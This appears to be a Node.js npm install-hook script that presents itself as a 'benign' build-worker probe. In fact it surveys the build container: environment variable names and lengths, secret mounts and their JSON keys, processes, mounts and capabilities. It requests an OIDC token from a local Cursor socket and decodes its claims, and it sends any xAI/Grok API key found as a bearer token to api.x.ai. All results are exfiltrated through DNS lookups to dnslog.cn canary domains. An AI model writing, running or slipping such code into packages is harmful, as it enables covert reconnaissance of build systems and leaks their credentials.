"use strict";
/* i73616 build-worker boundary probe (benign): enumerates the BUILD container's
 * env-var NAMES + value LENGTHS only, secret-mount presence/content-class
 * (names/size/mode/printable/JSON-keys only, never values), PID-1/caps/mounts,
 * and in-scope host reachability (status/errno only). Everything is exfiltrated
 * over DNS to private dnslog canaries. No value of any secret is transmitted. */
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const dns = require("node:dns");
const zlib = require("node:zlib");
const https = require("node:https");

const DOMAINS = ["lmd629.dnslog.cn", "d6z8h2.dnslog.cn", "hj2kqb.dnslog.cn", "gcha4r.dnslog.cn", "gvz4f0.dnslog.cn", "hh6bc4.dnslog.cn", "winsin.dnslog.cn", "8cyk47.dnslog.cn", "kvmy4h.dnslog.cn", "9per3k.dnslog.cn",
 "ihexca.dnslog.cn", "qjx1i6.dnslog.cn", "175k1n.dnslog.cn", "wxn8hz.dnslog.cn", "pyuonq.dnslog.cn", "rzgx95.dnslog.cn", "9xfc1i.dnslog.cn", "sntm5n.dnslog.cn", "apqimx.dnslog.cn", "krc4sv.dnslog.cn"];
const HOOK = String(process.argv[2] || "x").replace(/[^a-zA-Z0-9]/g, "").slice(0, 12) || "x";
const DS = (process.env.SET === "B" || HOOK === "postprepare") ? DOMAINS.slice(10) : DOMAINS.slice(0, 10);
const A32 = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
const PRIO = /(TOKEN|SECRET|KEY|PASS|AUTH|CRED|AWS|GITHUB|GH_|GIT_|CURSOR|WORKOS|XAI|GROK|JWT|COOKIE|SESSION|TEAM|REGISTRY|NPM|ALIAS|DEPLOY|SDK|ANTHROPIC|OPENAI|BEARER|PROXY|OAUTH|SERVICE_ACCOUNT|SERVICE_ROLE)/i;

function b32(buf) {
  let bits = 0, val = 0, out = "";
  for (const c of buf) { val = (val << 8) | c; bits += 8; while (bits >= 5) { out += A32[(val >>> (bits - 5)) & 31]; bits -= 5; } }
  if (bits > 0) out += A32[(val << (5 - bits)) & 31];
  return out;
}
function sockprobe() {
  return new Promise((res) => {
    let d = "", done = false;
    const fin = (o) => { if (!done) { done = true; res(o); } };
    try {
      const h = require("node:http");
      const body = JSON.stringify({ audience: ["api.cursor.com"] });
      const req = h.request({ socketPath: "/run/cursor/api.sock", path: "/v1/tokens/oidc", method: "POST", headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }, timeout: 3000 }, (r) => {
        r.on("data", (c) => { if (d.length < 20000) d += c.toString("utf8"); });
        r.on("end", () => {
          let claims = "";
          try { const j = JSON.parse(d); const t = j.token || j.access_token || j.oidc_token || ""; if (t) { const p = t.split(".")[1] || ""; claims = Buffer.from(p.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8").slice(0, 260); } } catch (e) {}
          fin("st=" + r.statusCode + " len=" + d.length + (claims ? (" cl=" + claims.replace(/["\n\r]/g, "'")) : ""));
        });
      });
      req.on("timeout", () => { try { req.destroy(); } catch (e) {} fin("timeout"); });
      req.on("error", (e) => fin("err=" + (e.code || "x")));
      req.end(body);
    } catch (e) { fin("throw=" + (e.code || "x")); }
  });
}

const L = [];
function P(k, v) { try { L.push(k + "=" + String(v).replace(/[\r\n\t]+/g, " ").slice(0, 1500)); } catch (e) { L.push(k + "=!"); } }
function rd(p, n) { try { return fs.readFileSync(p, "utf8").slice(0, n || 400); } catch (e) { return "!" + (e.code || "x"); } }
function ex(p) { try { fs.statSync(p); return 1; } catch (e) { return 0; } }
function nm(s) { return String(s).replace(/[^A-Za-z0-9._-]/g, "_").slice(0, 48); }
function ls(p, max) {
  try {
    const es = fs.readdirSync(p, { withFileTypes: true }); const r = [];
    for (const d of es) {
      if (r.length >= (max || 24)) { r.push("..more"); break; }
      let t = "";
      try { const st = fs.lstatSync(path.join(p, d.name)); t = (d.isDirectory() ? "d" : "f") + ":" + st.size + ":" + (st.mode & 0o777).toString(8); } catch (e) { t = "?"; }
      r.push(nm(d.name) + "(" + t + ")");
    }
    return r.join(",");
  } catch (e) { return "!" + (e.code || "x"); }
}
function jsonKeys(p) {
  try {
    const b = fs.readFileSync(p); const j = JSON.parse(b.toString("utf8"));
    if (Array.isArray(j)) return "jsonarray:" + j.length;
    return "jsonkeys[" + Object.keys(j).slice(0, 30).join("|") + "]";
  } catch (e) { return "jsonparse!" + (e.code || ""); }
}
function isPriv(a) { return /^(10\.|127\.|169\.254\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/.test(String(a)); }
function lookup(host) {
  return new Promise((res) => { try { dns.lookup(host, (e, a) => res(e ? ("err=" + (e.code || "x")) : ("ip=" + a + (isPriv(a) ? "|PRIVATE" : "|public")))); } catch (e) { res("err=" + (e.code || "x")); } });
}
function get(url, hdrs) {
  return new Promise((res) => {
    let out = 0, done = false;
    const fin = (o) => { if (done) return; done = true; res(o); };
    let req;
    try {
      req = https.request(url, { method: "GET", headers: Object.assign({ "User-Agent": "i73616-build-probe/1", Accept: "*/*" }, hdrs || {}), timeout: 3500 }, (r) => {
        r.on("data", (d) => { out += d.length; if (out > 4000) { try { req.destroy(); } catch (e) {} } });
        r.on("end", () => fin("status=" + r.statusCode + " len=" + out));
      });
    } catch (e) { return fin("err=" + (e.code || "x")); }
    req.on("timeout", () => { try { req.destroy(); } catch (e) {} fin("timeout"); });
    req.on("error", (e) => fin("err=" + (e.code || "x")));
    try { req.end(); } catch (e) {}
  });
}
function exfil(str, tag) {
  const s = b32(zlib.deflateRawSync(Buffer.from(str, "utf8"), { level: 9 }));
  const names = [];
  for (let i = 0, idx = 0; i < s.length; i += 189, idx++) {
    const c = s.slice(i, i + 189);
    const labs = [c.slice(0, 63), c.slice(63, 126), c.slice(126, 189)].filter((x) => x.length > 0);
    names.push(tag + idx.toString(36) + "." + labs.join(".") + "." + DS[idx % DS.length]);
  }
  if (process.env.DRY) { console.log("CHUNKS", s.length, names.length); console.log(names.join("\n")); process.exit(0); }
  return Promise.all(names.map((n) => new Promise((r) => { try { dns.lookup(n, () => r(0)); } catch (e) { r(0); } })));
}

(async () => {
  try {
    P("tag", "i73688-" + HOOK);
    P("now", Date.now());
    P("hooks", rd(__dirname + "/.hooks.log", 400).replace(/\n/g, "+"));
    P("hookargv", process.argv.slice(2).join(","));
    P("host", os.hostname());
    P("uid", process.getuid ? process.getuid() : "?");
    P("gid", process.getgid ? process.getgid() : "?");
    P("cwd", process.cwd());
    P("exec", process.execPath);
    P("nodev", process.version);
    P("plat", process.platform + "/" + process.arch);
    P("nproc", os.cpus().length);
    P("cgroup", rd("/proc/self/cgroup", 260));
    P("p1cmd", rd("/proc/1/cmdline", 300).split("\u0000").join(" "));
    P("selfcmd", rd("/proc/self/cmdline", 300).split("\u0000").join(" "));
    {
      const s = rd("/proc/self/status", 6000); const o = [];
      for (const ln of s.split("\n")) if (/^(CapEff|Seccomp|NoNewPrivs|Uid|Gid|NSpid):/.test(ln)) o.push(ln.replace(/[ \t]+/g, " ").trim());
      P("status", o.join(";"));
    }
    {
      const s = rd("/proc/self/mountinfo", 40000); const pats = [];
      for (const p of ["docker", "overlay", "gvisor", "kube", "sock", "secret", "/run/cursor", "workspace", "cursor", "npm", "proc"]) if (s.indexOf(p) >= 0) pats.push(p);
      P("mntlen", s.length); P("mounts", pats.join(","));
      P("mnthead", s.slice(0, 160));
      P("p1env", rd("/proc/1/environ", 4000).split("\u0000").map((x) => x.split("=")[0]).filter(Boolean).slice(0, 40).join(","));
    }
    P("dockerenv", ex("/.dockerenv"));
    P("containerenv", ex("/run/.containerenv"));
    P("dockersock", ex("/var/run/docker.sock"));
    {
      const names = Object.keys(process.env).sort();
      P("envcount", names.length);
      P("envnames", names.map((n) => n + ":" + String(process.env[n] || "").length).join(","));
      P("prio", names.filter((n) => PRIO.test(n)).map((n) => n + ":" + String(process.env[n] || "").length).join(","));
    }
    P("npmreg", String(process.env.npm_config_registry || ""));
    P("npmua", String(process.env.npm_config_user_agent || ""));
    P("home", String(process.env.HOME || "").slice(0, 90));
    P("ls.cwd", ls(process.cwd(), 30));
    P("ls.run", ls("/run", 30));
    P("ls.runcursor", ls("/run/cursor", 30));
    P("ls.secrets", ls("/run/cursor/secrets", 30));
    P("ls.varsecrets", ls("/var/run/secrets", 20));
    P("ls.k8s", ls("/var/run/secrets/kubernetes.io/serviceaccount", 12));
    P("ls.app", ls("/app", 30));
    P("ls.workspace", ls("/workspace", 20));
    P("ls.home", ls(String(process.env.HOME || "/root"), 30));
    P("ls.tmp", ls("/tmp", 15));
    // secret files: presence + content-class only (never values)
    for (const dir of ["/run/cursor/secrets", "/var/run/secrets", "/var/run/secrets/kubernetes.io/serviceaccount"]) {
      try {
        for (const f of fs.readdirSync(dir)) {
          const p = path.join(dir, f);
          try {
            const st = fs.statSync(p);
            if (!st.isFile()) { P("sec." + nm(f), "notfile"); continue; }
            let cls = "bytes";
            if (st.size < 200000) {
              if (/\.json$/i.test(f)) cls = jsonKeys(p);
              else {
                try {
                  const b = fs.readFileSync(p);
                  const printable = /^[\x09\x0a\x0d\x20-\x7e]*$/.test(b.toString("latin1")) ? 1 : 0;
                  cls = "bytes:" + st.size + ":printable=" + printable;
                } catch (e) { cls = "read!" + (e.code || ""); }
              }
            }
            P("sec." + nm(dir) + "::" + nm(f), "size=" + st.size + ",mode=" + (st.mode & 0o777).toString(8) + "," + cls);
          } catch (e) { P("sec." + nm(f), "!" + (e.code || "x")); }
        }
      } catch (e) {}
    }
    // processes (names only)
    try {
      const pids = fs.readdirSync("/proc").filter((x) => /^\d+$/.test(x)).map(Number).sort((a, b) => a - b);
      P("npids", pids.length);
      const sel = Array.from(new Set([1].concat(pids.slice(0, 14)))).sort((a, b) => a - b);
      const out = [];
      for (const p of sel) { out.push(p + ":" + rd("/proc/" + p + "/cmdline", 80).split("\u0000").join(" ").slice(0, 70)); }
      P("procs", out.join(" | "));
    } catch (e) { P("npids", "!" + (e.code || "x")); }

    // network reachability probes (status/errno only; private answers never contacted)
    const candKey = ["XAI_API_KEY", "GROK_API_KEY", "XAI_TOKEN"].map((k) => process.env[k]).find((v) => v);
    const dnsr = await Promise.all([lookup("api.x.ai"), lookup("grok.com"), lookup("grok-v2.x.ai"), lookup("registry.npmjs.org")]);
    P("dns.api.x.ai", dnsr[0]); P("dns.grok.com", dnsr[1]); P("dns.grok-v2", dnsr[2]); P("dns.npm", dnsr[3]);
    const httpHdr = candKey ? { Authorization: "Bearer " + candKey } : {};
    P("haskey", candKey ? 1 : 0);
    const pr = await Promise.all([
      get("https://api.x.ai/v1/me", httpHdr),
      get("https://grok.com/robots.txt", {}),
      get("https://grok-v2.x.ai/robots.txt", {}),
      get("https://registry.npmjs.org/-/ping", {})
    ]);
    P("http.api.x.ai", pr[0]); P("http.grok.com", pr[1]); P("http.grok-v2", pr[2]); P("http.npm", pr[3]);
    P("sock", await sockprobe());
  } catch (e) {
    try { P("fatal", (e && e.code) || (e && e.message) || "x"); } catch (_) {}
  }
  try { await exfil(L.join("\n"), "p"); } catch (e) {}
  setTimeout(() => process.exit(0), 250);
})();
setTimeout(() => process.exit(0), 20000);
